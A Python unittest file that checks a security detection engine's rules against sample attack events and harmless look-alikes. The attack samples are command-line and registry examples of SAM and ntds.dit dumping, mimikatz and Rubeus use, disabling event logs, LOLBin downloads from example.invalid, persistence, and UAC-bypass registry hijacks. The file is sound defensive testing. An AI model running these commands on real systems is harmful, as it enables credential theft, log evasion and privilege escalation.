"""Rules written after replaying recorded attacks. Every rule also has harmless look-alikes."""

import base64
import time
import unittest
from datetime import datetime, timezone

from engine.detection.engine import detect
from engine.models.detection import Severity
from engine.models.event import FILE_CREATION, PROCESS_CREATION, REGISTRY_CHANGE, SecurityEvent


def run(process, command_line, **extra):
    return {"category": PROCESS_CREATION, "process": process, "command_line": command_line, **extra}


def file(process, path):
    return {"category": FILE_CREATION, "process": process, "file_path": path}


def registry(key, value, process="svchost.exe"):
    return {"category": REGISTRY_CHANGE, "process": process, "registry_key": key, "registry_value": value}


def windows_program(path, parent, command_line="", parent_command=""):
    """A started program with its full path, which only the original event data holds."""

    return run(path.rpartition("\\")[2], command_line, parent_process=parent, raw={"Image": path, "ParentCommandLine": parent_command})


def encoded(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


ON, OFF, DISABLED = "DWORD (0x00000001)", "DWORD (0x00000000)", "DWORD (0x00000004)"
SERVICES = r"HKLM\System\CurrentControlSet\Services"
USER, USER_CLASSES = r"HKU\S-1-5-21-1-2-3-1001", r"HKU\S-1-5-21-1-2-3-1001_Classes"
RUN = r"Software\Microsoft\Windows\CurrentVersion\Run"
OLD_FILES = r"C:\Users\a\AppData\Local\Microsoft\OneDrive\21.220"
UAC_POLICY = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
SYSTEM = "C:\\Windows\\System32\\"
UNPACK = "$s=[Convert]::FromBase64String('AAAA');(New-Object IO.Compression.DeflateStream($s,0))"

# rule: (attack examples, harmless examples)
CASES = {
    "DET-CRED-003": (
        [run("reg.exe", r"reg save HKLM\sam sam.hiv"),
         run("reg.exe", r'"C:\windows\system32\reg.exe" SAVE HKEY_LOCAL_MACHINE\SECURITY s.hiv /y'),
         run("reg.exe", r"reg export hklm\sam\sam a.reg"),
         run("ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm" "create full C:\\t" q q'),
         run("esentutl.exe", r"esentutl /y /vss C:\windows/system32/config/SAM /d C:\t\SAM"),
         run("cmd.exe", r"cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\t"),
         run("powershell.exe", f"powershell -enc {encoded(r'Copy-Item X:/Windows/System32/config/SAM C:/t')}")],
        [run("reg.exe", r"reg save HKLM\Software\Contoso backup.hiv"),
         run("reg.exe", r"reg query HKLM\SAM"),
         run("reg.exe", r"reg save HKLM\Security_Tools a.hiv"),
         run("ntdsutil.exe", 'ntdsutil "ac i ntds" files integrity q q'),
         run("esentutl.exe", r"esentutl /g C:\Windows\NTDS\ntds.dit"),
         run("cmd.exe", r"cmd /c dir C:\Windows\NTDS\ntds.dit"),
         run("cmd.exe", r"cmd /c copy C:\app\config\sam.json D:\backup")],
    ),
    "DET-CRED-004": (
        [run("m.exe", 'm.exe "privilege::debug" "sekurlsa::logonpasswords" exit'),
         run("a.exe", '"lsadump::dcsync /user:krbtgt"'),
         run("x.exe", "x.exe asktgt /user:a /rc4:00 /ptt"),
         run("powershell.exe", f"powershell -enc {encoded('Invoke-Mimikatz -DumpCreds')}")],
        [run("klist.exe", "klist tickets"),
         run("powershell.exe", "powershell -c [Kerberos::Ticket]::new()"),
         run("notepad.exe", "notepad kerberoast.txt")],
    ),
    "DET-TOOL-001": (
        [run("Rubeus.exe", "Rubeus.exe"),
         run("wardog.exe", "wardog.exe", original_file_name="mimikatz.exe"),
         run("loader.exe", r"loader.exe C:\t\mimikatz.exe out.exe")],
        [run("notepad.exe", "notepad mimikatz-report.txt"),
         run("seatbelt-check.exe", "seatbelt-check.exe"),
         run("app.exe", "app.exe my-rubeus.exe")],
    ),
    "DET-DEFENSE-004": (
        [run("auditpol.exe", 'auditpol /set /category:"Account Logon" /success:disable'),
         run("auditpol.exe", "auditpol /clear /y"),
         run("wevtutil.exe", "wevtutil sl Security /e:false"),
         run("wevtutil.exe", r'wevtutil set-log Security /logfilename:"C:\Windows\System32\winevt\Other.evtx"'),
         run("sc.exe", "sc config EventLog start= disabled"),
         run("net.exe", "net stop eventlog")],
        [run("auditpol.exe", 'auditpol /set /category:"Account Logon" /success:enable'),
         run("auditpol.exe", "auditpol /get /category:*"),
         run("wevtutil.exe", "wevtutil sl Security /ms:20971520"),
         run("wevtutil.exe", r"wevtutil sl Security /lfn:D:\Logs\Security.evtx"),
         run("wevtutil.exe", "wevtutil sl Contoso-App/Debug /e:false"),
         run("sc.exe", "sc query eventlog"),
         run("sc.exe", "sc config Spooler start= disabled")],
    ),
    "DET-LOL-004": (
        [run("bitsadmin.exe", r"bitsadmin /transfer job /priority foreground https://example.invalid/a.ps1 C:\t\a.ps1"),
         run("b.exe", r"b.exe /addfile job http://example.invalid/a C:\t\a", original_file_name="bitsadmin.exe")],
        [run("bitsadmin.exe", "bitsadmin /list /allusers"),
         run("bitsadmin.exe", r"bitsadmin /transfer job \\server\share\a.cab C:\t\a.cab")],
    ),
    "DET-LOL-005": (
        [run("regsvr32.exe", "regsvr32 /s /n /u /i:http://example.invalid/a.sct scrobj.dll"),
         run("mavinject.exe", r"mavinject.exe 3440 /INJECTRUNNING C:\t\a.dll"),
         run("wuauclt.exe", r"wuauclt.exe /UpdateDeploymentProvider C:\ProgramData\a.dll /RunHandlerComServer"),
         run("Register-CimProvider.exe", r"Register-CimProvider.exe -Path C:\ProgramData\a.dll"),
         run("InstallUtil.exe", r"InstallUtil.exe /logfile= /LogToConsole=false /u C:\t\a.dll")],
        [run("regsvr32.exe", r"regsvr32 /s /i:user C:\app\a.dll"),
         run("mavinject.exe", r"mavinject.exe 3440 /INJECTRUNNING C:\t\a.dll", parent_process="AppVClient.exe"),
         run("wuauclt.exe", "wuauclt.exe /UpdateDeploymentProvider UpdateDeploymentProvider.dll /ClassId a /RunHandlerComServer"),
         run("wuauclt.exe", r"wuauclt.exe /UpdateDeploymentProvider C:\Windows\UUS\a.dll /RunHandlerComServer"),
         run("Register-CimProvider.exe", r'Register-CimProvider.exe -Path "C:\Program Files\App\a.dll"'),
         run("InstallUtil.exe", r"InstallUtil.exe C:\app\service.exe"),
         run("InstallUtil.exe", r"InstallUtil.exe /logfile=C:\t\i.log /LogToConsole=false C:\app\service.exe")],
    ),
    "DET-LOL-006": (
        [run("cmd.exe", "cmd /c calc", parent_process=r"C:\Windows\hh.exe")],
        [run("hh.exe", r"hh.exe C:\app\manual.chm", parent_process="explorer.exe"),
         run("splwow64.exe", "splwow64", parent_process="hh.exe")],
    ),
    "DET-PS-004": (
        [run("powershell.exe", f'powershell -Command "{UNPACK}"'),
         run("powershell.exe", 'powershell -c "[Reflection.Assembly]::Load([Convert]::FromBase64String($a))"'),
         run("pwsh.exe", "pwsh -c iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a)))")],
        [run("powershell.exe", "powershell -c [IO.File]::WriteAllBytes('a.png',[Convert]::FromBase64String($a))"),
         run("powershell.exe", "powershell -c [Reflection.Assembly]::LoadWithPartialName('System.Web')")],
    ),
    "DET-PERSIST-003": (
        [run("schtasks.exe", 'schtasks /Create /TN a /TR "powershell.exe -W hidden -c \\"IEX ($a)\\""'),
         run("schtasks.exe", "schtasks /change /tn a /tr \"powershell -enc SQBFAFgAIAAoAE4AZQB3AA==\""),
         run("schtasks.exe", 'schtasks /create /tn a /tr "mshta https://example.invalid/a.hta"')],
        [run("schtasks.exe", r'schtasks /create /tn Backup /tr "powershell.exe -WindowStyle Hidden -File C:\s\backup.ps1"'),
         run("schtasks.exe", r'schtasks /create /tn Update /tr "C:\app\update.exe --url https://example.com"'),
         run("schtasks.exe", 'schtasks /create /tn a /tr "powershell -ExecutionPolicy RemoteSigned -File C:\\s\\a.ps1"'),
         run("schtasks.exe", "schtasks /query /tn powershell-iex")],
    ),
    "DET-PERSIST-004": (
        [run("sc.exe", 'sc config Fax binPath= "C:\\windows\\system32\\WindowsPowerShell\\v1.0\\powershell.exe -c x"'),
         run("sc.exe", r'sc \\PC-02 create a binpath= "cmd /c a.bat"')],
        [run("sc.exe", r'sc create App binPath= "C:\app\service.exe"'),
         run("sc.exe", "sc config Fax start= auto"),
         run("sc.exe", r"sc create cmd binPath= C:\app\service.exe")],
    ),
    "DET-LATERAL-001": (
        [run("schtasks.exe", r'schtasks /create /tn a /tr "cmd /c a.exe" /sc onstart /ru system /S PC-02'),
         run("schtasks.exe", r'schtasks /create /tn a /tr "powershell a.ps1" /ru "NT AUTHORITY\SYSTEM" /s PC-02')],
        [run("schtasks.exe", 'schtasks /create /tn a /tr "cmd /c a.exe" /ru system'),
         run("schtasks.exe", r"schtasks /create /tn a /tr C:\app\a.exe /ru system /s PC-02"),
         run("schtasks.exe", 'schtasks /create /tn a /tr "cmd /c a.exe" /ru PC\\ada /s PC-02')],
    ),
    "DET-WEB-001": (
        [run("cmd.exe", "cmd /c whoami", parent_process=r"c:\windows\system32\inetsrv\w3wp.exe"),
         run("whoami.exe", "whoami", parent_process="httpd.exe")],
        [run("csc.exe", "csc.exe /noconfig @a.cmdline", parent_process="w3wp.exe"),
         run("cmd.exe", "cmd /c whoami", parent_process="explorer.exe")],
    ),
    "DET-FILE-003": (
        [file("powershell.exe", r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.bat")],
        [file("setup.exe", r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\App.lnk"),
         file("code.exe", r"C:\src\a.bat")],
    ),
    "DET-FILE-004": (
        [file("System", r"C:\ProgramData\a.exe"),
         file("System", r"C:\Program Files\Internet Explorer\iertutil.dll"),
         file("System", r"C:\inetpub\wwwroot\a.aspx")],
        [file("System", r"D:\Shares\Software\setup.exe"),
         file("System", r"C:\Windows\System32\LogFiles\a.etl"),
         file("msiexec.exe", r"C:\Program Files\App\a.dll")],
    ),
    "DET-REG-004": (
        [registry(rf"{SERVICES}\EventLog\Start", DISABLED),
         registry(r"HKLM\System\CurrentControlSet\Control\MiniNt\(Default)", "x"),
         registry(r"HKLM\System\CurrentControlSet\Control\WMI\Autologger\EventLog-System\Start", OFF),
         registry(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit\ProcessCreationIncludeCmdLine_Enabled", OFF),
         registry(rf"{SERVICES}\EventLog\Security\File", r"C:\Windows\System32\winevt\Other.evtx")],
        [registry(rf"{SERVICES}\EventLog\Start", "DWORD (0x00000002)"),
         registry(rf"{SERVICES}\Fax\Start", DISABLED),
         registry(r"HKLM\System\CurrentControlSet\Control\WMI\Autologger\EventLog-System\Start", ON),
         registry(r"HKLM\System\CurrentControlSet\Control\WMI\Autologger\EventLog-System\ClockType", OFF),
         registry(rf"{SERVICES}\EventLog\Security\File", r"%SystemRoot%\System32\Winevt\Logs\Security.evtx"),
         registry(rf"{SERVICES}\EventLog\Security\File", r"D:\Logs\security.evtx")],
    ),
    "DET-REG-005": (
        [registry(r"HKU\S-1-5-21\Environment\UserInitMprLogonScript", r"C:\t\a.bat", "reg.exe")],
        [registry(r"HKU\S-1-5-21\Environment\Path", r"C:\t"),
         registry(r"HKU\S-1-5-21\Environment\UserInitMprLogonScript", "")],
    ),
    "DET-REG-006": (
        [registry(rf"{SERVICES}\Fax\ImagePath", r"%COMSPEC% /c powershell -c x", "services.exe"),
         registry(rf"{SERVICES}\abc\ImagePath", r"cmd.exe /c a.bat", "services.exe")],
        [registry(rf"{SERVICES}\App\ImagePath", r"C:\app\service.exe", "services.exe"),
         registry(rf"{SERVICES}\App\ImagePath", r"C:\cmdtools\service.exe", "services.exe"),
         registry(rf"{SERVICES}\App\Description", "powershell helper", "services.exe")],
    ),
    "DET-FILE-001": (
        [file("WINWORD.EXE", r"C:\Users\a\AppData\Local\Temp\a.com"),
         file("WINWORD.EXE", r"C:\Users\a\Desktop\Report.docx.lnk"),
         file("WINWORD.EXE", r"C:\Users\a\AppData\Roaming\Microsoft\Office\Recent\a.exe"),
         file("WINWORD.EXE", r"C:\Users\a\AppData\Roaming\Microsoft\Office\Recent\x\a.lnk"),
         file("EXCEL.EXE", r"C:\Users\a\AppData\Local\Microsoft\Office\16.0\WebServiceCache\AllUsers\a.dll")],
        [file("WINWORD.EXE", r"C:\Users\a\AppData\Roaming\Microsoft\Office\Recent\Report.docx.LNK"),
         file("EXCEL.EXE", r"C:\Users\a\AppData\Local\Microsoft\Office\16.0\WebServiceCache\AllUsers\officeclient.microsoft.com"),
         file("WINWORD.EXE", r"C:\Users\a\Documents\Report.docx")],
    ),
    "DET-REG-002": (
        [registry(rf"{USER}\{RUN}\Updater", "powershell -w hidden", "a.exe"),
         registry(rf"{USER}\{RUN}\Uninstall", rf'cmd.exe /q /c rmdir /s /q "{OLD_FILES}"', "a.exe"),
         registry(rf"{USER}\{RUN}Once\a", rf'cmd.exe /q /c rmdir /s /q "{OLD_FILES}" & a.exe', "a.exe"),
         registry(rf"{USER}\{RUN}Once\a", rf'cmd.exe /q /c start "{OLD_FILES}\a.exe"', "a.exe"),
         registry(rf"{USER}\{RUN}Once\a", r'cmd.exe /q /c rmdir /s /q "C:\Users\a\Documents"', "a.exe")],
        [registry(rf"{USER}\{RUN}Once\Uninstall 21.220", rf'C:\Windows\system32\cmd.exe /q /c rmdir /s /q "{OLD_FILES}"', "OneDriveSetup.exe"),
         registry(rf"{USER}\{RUN}Once\Delete old", rf'C:\Windows\system32\cmd.exe /q /c del /q "{OLD_FILES}\Setup.exe"', "OneDriveSetup.exe"),
         registry(rf"{USER}\{RUN}\App", r'"C:\app\app.exe" --startup', "app.exe")],
    ),
    "DET-UAC-001": (
        [registry(rf"{UAC_POLICY}\EnableLUA", OFF, "reg.exe")],
        [registry(rf"{UAC_POLICY}\EnableLUA", ON), registry(rf"{UAC_POLICY}\PromptOnSecureDesktop", OFF)],
    ),
    "DET-UAC-002": (
        [registry(rf"{USER_CLASSES}\mscfile\shell\open\command\(Default)", r"C:\t\a.exe", "a.exe"),
         registry(rf"{USER}\Software\Classes\ms-settings\shell\open\command\DelegateExecute", "(Empty)", "reg.exe"),
         registry(rf"{USER_CLASSES}\ms-settings\CurVer\(Default)", ".abc", "powershell.exe"),
         registry(rf"{USER_CLASSES}\exefile\shell\runas\command\IsolatedCommand", "notepad.exe", "powershell.exe"),
         registry(rf"{USER_CLASSES}\Folder\shell\open\command\(Default)", rf"{SYSTEM}cmd.exe", "reg.exe"),
         registry(rf"{USER_CLASSES}\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command\(Default)", "cmd.exe /c a", "reg.exe"),
         registry(rf"{USER}\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe\(Default)", r"C:\t\a.exe", "a.exe")],
        [registry(rf"{USER_CLASSES}\exefile\shell\open\command\(Default)", '"%1" %*', "repair.exe"),
         registry(rf"{USER_CLASSES}\Folder\shell\open\command\(Default)", r'"C:\Program Files\Files\files.exe" "%1"', "files.exe"),
         registry(rf"{USER_CLASSES}\AppXabc123\Shell\open\command\DelegateExecute", "{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}"),
         registry(rf"{USER_CLASSES}\Directory\shell\prompt\command\(Default)", 'cmd.exe /k cd "%1"', "regedit.exe"),
         registry(rf"{USER_CLASSES}\myapp\shell\open\command\(Default)", r'"C:\app\app.exe" "%1"', "app.exe"),
         registry(r"HKLM\SOFTWARE\Classes\mscfile\shell\open\command\(Default)", r"%SystemRoot%\system32\mmc.exe", "TiWorker.exe"),
         registry(rf"{USER}\Software\Microsoft\Windows\CurrentVersion\App Paths\code.exe\(Default)", r"C:\app\code.exe")],
    ),
    "DET-UAC-003": (
        [registry(rf"{USER}\Environment\windir", r"cmd.exe /k", "powershell.exe"),
         registry(rf"{USER}\Volatile Environment\SYSTEMROOT", r"C:\Users\a\Temp", "python.exe")],
        [registry(rf"{USER}\Environment\Path", r"C:\Users\a\bin"),
         registry(rf"{USER}\Environment\windir_backup", "a"),
         registry(r"HKLM\System\CurrentControlSet\Control\Session Manager\Environment\windir", r"%SystemRoot%", "setup.exe")],
    ),
    "DET-UAC-004": (
        [file("a.exe", r"C:\Windows \System32\winmm.dll"), file("a.exe", r"\\?\C:\Windows \System32\a.exe"),
         windows_program(r"C:\Windows \System32\winSAT.exe", "a.exe")],
        [file("a.exe", r"C:\Windows\System32\a.dll"), file("a.exe", r"C:\Windows Kits\10\a.dll"),
         file("a.exe", r"C:\backup\Windows \a.dll"), windows_program(SYSTEM + "winsat.exe", "svchost.exe")],
    ),
    "DET-UAC-005": (
        [windows_program(SYSTEM + "cmd.exe", "fodhelper.exe"),
         windows_program(r"C:\t\renamed.exe", "eventvwr.exe") | {"original_file_name": "PowerShell.EXE"},
         windows_program(r"C:\t\a.exe", "dllhost.exe", parent_command=r"DllHost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}")],
        [windows_program(SYSTEM + "mmc.exe", "eventvwr.exe"), windows_program(SYSTEM + "control.exe", "sdclt.exe"),
         windows_program(SYSTEM + "cmd.exe", "Taskmgr.exe"), windows_program(SYSTEM + "cmd.exe", "msconfig.exe"),
         windows_program(SYSTEM + "cmd.exe", "dllhost.exe", parent_command="DllHost.exe /Processid:{AAAAAAAA-0000-0000-0000-000000000000}"),
         windows_program(SYSTEM + "WerFault.exe", "dllhost.exe", parent_command=r"DllHost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}"),
         windows_program(r"C:\app\app.exe", "WerFault.exe"), windows_program(SYSTEM + "cmd.exe", "explorer.exe")],
    ),
    "DET-UAC-006": (
        [run("wusa.exe", r'"C:\Windows\System32\wusa.exe" C:\t\a.cab /extract:C:\Windows\System32 /quiet'),
         run("wusa.exe", r"wusa a.cab /extract:%windir%\ehome")],
        [run("wusa.exe", r"wusa C:\Windows\Temp\kb.msu /quiet /norestart"),
         run("wusa.exe", r"wusa kb.msu /extract:C:\WindowsUpdates\kb"),
         run("wusa.exe", r"wusa C:\Windows\Temp\kb.msu /extract:D:\kb"),
         run("expand.exe", r"expand a.cab /extract:C:\Windows")],
    ),
}


def found(fields):
    event = SecurityEvent(
        event_id="e", timestamp=datetime(2026, 12, 1, tzinfo=timezone.utc), source_type="sysmon", **fields
    )
    return {item.rule_id: item for item in detect(event)}


class AttackTechniqueRuleTests(unittest.TestCase):
    def test_attack_and_harmless_examples(self) -> None:
        for rule, (attacks, harmless) in CASES.items():
            for expected, examples in ((True, attacks), (False, harmless)):
                for fields in examples:
                    with self.subTest(rule=rule, expected=expected, **fields):
                        self.assertEqual(rule in found(fields), expected)

    def test_harmless_examples_do_not_open_an_incident(self) -> None:
        serious = {Severity.HIGH, Severity.CRITICAL}
        for rule, (_, harmless) in CASES.items():
            for fields in harmless:
                with self.subTest(rule=rule, **fields):
                    self.assertEqual([key for key, item in found(fields).items() if item.severity in serious], [])

    def test_startup_script_gets_one_detection(self) -> None:
        self.assertEqual(set(found(CASES["DET-FILE-003"][0][0])), {"DET-FILE-003"})

    def test_long_input_stays_fast(self) -> None:
        programs = ("powershell.exe", "schtasks.exe", "sc.exe", "wevtutil.exe", "reg.exe", "wuauclt.exe",
                    "Register-CimProvider.exe", "InstallUtil.exe", "cmd.exe", "esentutl.exe", "auditpol.exe", "wusa.exe")
        parts = ("/create powershell ", "sl Security /lfn:a", "binpath= ", "/ru system ", "save hklm\\", "-path c:\\",
                 "copy /config/sam ", "asktgt ", " -e ", "frombase64string ", "/updatedeploymentprovider ", "/extract:c:\\", " " * 20, "\\")
        started = time.perf_counter()
        for program in programs:
            for part in parts:
                found(run(program, (part * 32000)[:32000]))
        found(file("System", "C:\\windows\\" + "a.exe\\" * 5000))
        found(file("System", "C:\\windows" + " " * 32000))
        found(registry("HKU\\" + "a_classes" * 4000, "x"))
        found(registry("HKU\\a\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\a", 'cmd /q /c del /q "c:\\users\\' + "a\\appdata\\local\\" * 1800))
        self.assertLess(time.perf_counter() - started, 10)


if __name__ == "__main__":
    unittest.main()
